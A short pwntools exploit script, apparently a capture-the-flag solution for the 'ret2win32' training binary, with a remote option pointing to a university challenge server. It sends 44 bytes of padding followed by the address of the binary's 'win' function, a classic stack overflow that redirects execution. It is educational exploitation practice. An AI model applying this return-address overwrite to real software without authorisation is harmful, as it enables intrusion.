#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template ret2win32
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'ret2win32')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("cyberchallenge.diag.uniroma1.it", 5024)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)
# Stripped:   No

win = 0x8048659
offset = 44

payload = flat(
    b"A"*offset,   # Offset where saved registers is included
    win
)

io = start()

print(io.recvuntil(b"> ").decode())

io.sendline(payload)

print(io.recvline().decode())


io.close()

